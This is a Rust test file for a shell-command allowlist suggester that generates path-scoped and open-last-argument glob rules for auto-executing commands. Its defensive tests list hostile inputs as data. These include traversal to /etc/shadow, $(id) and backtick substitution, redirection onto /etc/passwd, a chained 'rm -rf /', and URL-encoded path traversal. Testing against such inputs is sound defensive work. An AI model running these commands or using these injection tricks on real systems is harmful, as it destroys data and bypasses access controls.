    // --- #588: pfad-begrenzt und letztes Argument offen -------------------

    async fn auto(s: &PatternSuggestionDto, cmd: &str) -> bool {
        decision_with(s, cmd).await == Decision::AutoExec
    }

    #[tokio::test]
    async fn test_path_scoped_tail_matches_siblings_only() {
        let s = by_kind("tail -n 100 /var/log/syslog", SuggestionKind::PathScoped);
        assert_eq!(values(&s), ["tail -n * /var/log/*"]);
        assert!(auto(&s, "tail -n 100 /var/log/syslog").await);
        assert!(auto(&s, "tail -n 50 /var/log/auth.log").await);
        assert!(!auto(&s, "tail -n 50 /var/log/nginx/access.log").await);
        assert!(!auto(&s, "tail -n 50 /etc/shadow").await);
        assert!(!auto(&s, "tail -n 50 /var/log/../../etc/shadow").await);
        assert!(!auto(&s, "tail -n 50 /var/log/..").await);
    }

    #[tokio::test]
    async fn test_path_scoped_ls_lists_directory_too() {
        let s = by_kind("ls -la /etc/nginx", SuggestionKind::PathScoped);
        assert_eq!(values(&s), ["ls -la /etc/*", "ls -la /etc/nginx/*"]);
        assert!(auto(&s, "ls -la /etc/nginx").await);
        assert!(auto(&s, "ls -la /etc/nginx/nginx.conf").await);
        // Traversal wird normalisiert: nur was wirklich im Elternverzeichnis
        // liegt, trifft; ein Ausbruch daraus nicht.
        assert!(!auto(&s, "ls -la /etc/nginx/../../root").await);
        assert!(!auto(&s, "ls -la /etc/nginx/../../etc/nginx/../../root").await);
        assert!(!auto(&s, "ls -la /etc/$(id)").await);
        assert!(!auto(&s, "ls -la /etc/`id`").await);
        assert!(!auto(&s, "ls -la /etc/nginx/sites/x").await);
    }

    #[test]
    fn test_path_scoped_skipped_for_root_parent_and_unsafe_paths() {
        for cmd in [
            "cat /etc",
            "cat /etc/",
            "cat /etc/../x",
            "cat /etc/./x",
            "cat /etc//x",
            "cat /a/b /c/d",
            "cat --file=/a/b",
            "cat /etc/$(id)",
            "cat 'a b'/x",
            "curl http://host/x",
        ] {
            assert!(
                !suggest_rule_patterns(cmd)
                    .iter()
                    .any(|s| s.kind == SuggestionKind::PathScoped),
                "{cmd}"
            );
        }
    }

    #[tokio::test]
    async fn test_last_arg_open_systemctl_and_docker() {
        let s = by_kind("systemctl restart nginx", SuggestionKind::LastArgOpen);
        assert_eq!(values(&s), ["systemctl restart *"]);
        assert!(auto(&s, "systemctl restart apache2").await);
        assert!(!auto(&s, "systemctl stop nginx").await);
        let s = by_kind("docker logs -f web", SuggestionKind::LastArgOpen);
        assert_eq!(values(&s), ["docker logs -f *"]);
        assert!(auto(&s, "docker logs -f db").await);
        assert!(!auto(&s, "docker rm -f web").await);
    }

    #[test]
    fn test_last_arg_open_skipped_for_paths_options_and_short_commands() {
        for cmd in [
            "cat /var/log/x",
            "ls foo",
            "ls -la",
            "ls",
            "tail -n 100 /a/b",
        ] {
            assert!(
                !suggest_rule_patterns(cmd)
                    .iter()
                    .any(|s| s.kind == SuggestionKind::LastArgOpen),
                "{cmd}"
            );
        }
    }

    #[test]
    fn test_new_suggestions_sit_between_exact_and_tool() {
        let kinds: Vec<_> = suggest_rule_patterns("systemctl restart nginx")
            .iter()
            .map(|s| s.kind)
            .collect();
        assert_eq!(
            kinds,
            [
                SuggestionKind::Exact,
                SuggestionKind::LastArgOpen,
                SuggestionKind::Subcommand,
                SuggestionKind::Tool
            ]
        );
    }

    #[tokio::test]
    async fn test_path_scoped_per_segment_in_pipeline() {
        let command = "cat /var/log/syslog | grep error";
        let s = by_kind(command, SuggestionKind::PathScoped);
        assert_eq!(values(&s), ["cat /var/log/*", "grep error"]);
        assert!(auto(&s, command).await);
    }

    /// Property: jeder neue Vorschlag lässt das bestätigte Kommando
    /// automatisch zu, trifft nie ein anderes Programm/Unterkommando und
    /// lässt Umleitung/Substitution/Wrapper/kodierte Pfade nicht durch.
    #[tokio::test]
    async fn test_new_suggestions_property_and_adversarial() {
        let commands = [
            "tail -n 100 /var/log/syslog",
            "ls -la /etc/nginx",
            "systemctl restart nginx",
            "docker logs -f web",
            "cat /var/log/syslog | grep error",
            "journalctl -u nginx -n 50",
        ];
        for cmd in commands {
            for s in suggest_rule_patterns(cmd).into_iter().filter(|s| {
                matches!(
                    s.kind,
                    SuggestionKind::PathScoped | SuggestionKind::LastArgOpen
                )
            }) {
                assert!(auto(&s, cmd).await, "{cmd} / {:?}", values(&s));
                let tool = cmd.split_whitespace().next().unwrap();
                let other = format!("other{tool} x");
                assert!(!auto(&s, &other).await);
                for evil in [
                    format!("{cmd} > /etc/passwd"),
                    format!("{cmd} $(id)"),
                    format!("{cmd} `id`"),
                    format!("env X=1 {cmd}"),
                    format!("{cmd}; rm -rf /"),
                ] {
                    assert!(!auto(&s, &evil).await, "{evil} via {:?}", values(&s));
                }
                if s.kind == SuggestionKind::PathScoped {
                    let evil = format!("{cmd}/%2e%2e/x");
                    assert!(!auto(&s, &evil).await, "{evil}");
                }
            }
        }
    }

    // --- Issue #1356: batch save and per-segment suggestions ---------------

    #[test]
    fn segment_suggestions_derive_only_from_the_segment() {
        let s = suggest_segment_patterns("ls -la /tmp");
        assert!(s.iter().any(|x| x.kind == SuggestionKind::Exact));
        assert!(s.iter().any(|x| x.kind == SuggestionKind::Tool));
        assert!(s.len() <= MAX_SUGGESTIONS);
        assert!(suggest_segment_patterns("  ").is_empty());
        // Non-plain tool: exact only.
        let s = suggest_segment_patterns("FOO=1 ls");
        assert!(s.iter().all(|x| x.kind == SuggestionKind::Exact));
    }

    fn candidate(
        kind: SuggestionKind,
        patterns: Vec<SuggestionPatternDto>,
    ) -> PatternSuggestionDto {
        PatternSuggestionDto {
            kind,
            names: Vec::new(),
            patterns,
        }
    }

    /// `keep_covering_distinct` drops a candidate that does not match the
    /// segment the way the engine matches an allow rule. Fails without the
    /// `suggestion_covers` filter: the `other` candidate would stay.
    #[test]
    fn keep_covering_distinct_drops_a_candidate_that_does_not_cover() {
        let kept = keep_covering_distinct(
            vec![
                candidate(SuggestionKind::Exact, vec![exact("ls -la")]),
                candidate(SuggestionKind::Exact, vec![exact("other")]),
            ],
            &["ls -la".to_string()],
        );
        assert_eq!(kept.len(), 1);
        assert_eq!(kept[0].patterns, vec![exact("ls -la")]);
    }

    /// Two candidates with the same set of patterns (in another order, other
    /// kind) collapse to the first. Fails without the `same_set` dedup.
    #[test]
    fn keep_covering_distinct_collapses_the_same_pattern_set() {
        let kept = keep_covering_distinct(
            vec![
                candidate(SuggestionKind::PathScoped, vec![exact("ls"), glob("ls *")]),
                candidate(SuggestionKind::Tool, vec![glob("ls *"), exact("ls")]),
            ],
            &["ls".to_string()],
        );
        assert_eq!(kept.len(), 1);
        assert_eq!(kept[0].kind, SuggestionKind::PathScoped);
    }

    /// The dedup also runs on the `suggest_segment_patterns` path: for a
    /// single-token segment the tool candidate repeats the exact pattern.
    #[test]
    fn segment_suggestions_do_not_repeat_the_same_pattern_set() {
        let s = suggest_segment_patterns("uptime");
        assert_eq!(s.len(), 1);
        assert_eq!(s[0].kind, SuggestionKind::Exact);
    }
}
